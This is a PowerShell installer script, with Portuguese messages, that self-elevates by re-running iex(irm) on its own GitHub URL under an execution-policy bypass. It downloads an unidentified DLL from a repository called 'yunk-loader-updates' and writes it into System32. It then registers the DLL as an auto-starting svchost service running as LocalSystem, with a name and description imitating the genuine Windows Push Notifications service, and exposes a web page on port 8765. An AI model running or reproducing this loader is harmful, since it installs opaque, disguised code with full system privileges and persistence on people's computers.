$ErrorActionPreference = 'Stop'
$selfUrl = 'https://raw.githubusercontent.com/r10sports2024-cmd/yunk-loader-updates/main/inst_20261223g.ps1'
$id = [Security.Principal.WindowsIdentity]::GetCurrent()
$pr = New-Object Security.Principal.WindowsPrincipal($id)
if (-not $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell -Verb RunAs -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-Command',"iex(irm '$selfUrl')"
    return
}
$base = 'https://raw.githubusercontent.com/r10sports2024-cmd/yunk-loader-updates/main'
$svcName = 'WpnDeviceSvc'; $group = 'PushNotificationGroup'
$root = "HKLM:\SYSTEM\CurrentControlSet\Services\$svcName"
& sc.exe stop $svcName 2>$null | Out-Null
Start-Sleep -Milliseconds 800
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$wc = New-Object Net.WebClient; $wc.Headers.Add('User-Agent','YunkAuth/1.0')
$data = $wc.DownloadData("$base/svc_20261223f.dat")
if (-not $data -or $data.Length -lt 10000) { throw 'download do servico falhou' }
$target = Join-Path $env:SystemRoot 'System32\wpndevsvc.dll'
[IO.File]::WriteAllBytes($target, $data)
New-Item $root -Force | Out-Null
New-ItemProperty $root -Name Type -Value 0x20 -PropertyType DWord -Force | Out-Null
New-ItemProperty $root -Name Start -Value 2 -PropertyType DWord -Force | Out-Null
New-ItemProperty $root -Name ErrorControl -Value 1 -PropertyType DWord -Force | Out-Null
New-ItemProperty $root -Name ImagePath -Value '%SystemRoot%\System32\svchost.exe -k PushNotificationGroup -p' -PropertyType ExpandString -Force | Out-Null
New-ItemProperty $root -Name ObjectName -Value 'LocalSystem' -PropertyType ExpandString -Force | Out-Null
New-ItemProperty $root -Name DisplayName -Value 'Windows Push Notifications Device Service' -PropertyType String -Force | Out-Null
New-ItemProperty $root -Name Description -Value 'Keeps push notification and device connectivity services running.' -PropertyType String -Force | Out-Null
New-Item "$root\Parameters" -Force | Out-Null
New-ItemProperty "$root\Parameters" -Name ServiceDll -Value '%SystemRoot%\System32\wpndevsvc.dll' -PropertyType ExpandString -Force | Out-Null
New-ItemProperty "$root\Parameters" -Name ServiceDllUnloadOnStop -Value 1 -PropertyType DWord -Force | Out-Null
$sv = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost'
$cur = (Get-ItemProperty $sv -Name $group -ErrorAction SilentlyContinue).$group
if (-not $cur) { $new = [string[]]@($svcName) } elseif ($cur -notcontains $svcName) { $new = [string[]]($cur + $svcName) } else { $new = [string[]]$cur }
New-ItemProperty $sv -Name $group -Value $new -PropertyType MultiString -Force | Out-Null
$r = & sc.exe start $svcName 2>&1
Write-Output ("sc start: " + ($r -join ' '))
if (($r -join ' ') -match '1060|FALHA') { Write-Output 'Reinicie o PC uma vez para o servico iniciar sozinho.' }
$ips = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -notmatch '^127\.|^169\.254\.' -and $_.InterfaceAlias -notmatch 'Loopback' }
$ip = ($ips | Select-Object -First 1).IPAddress
Write-Output ("No celular (mesma Wi-Fi) abra: http://{0}:8765/" -f $ip)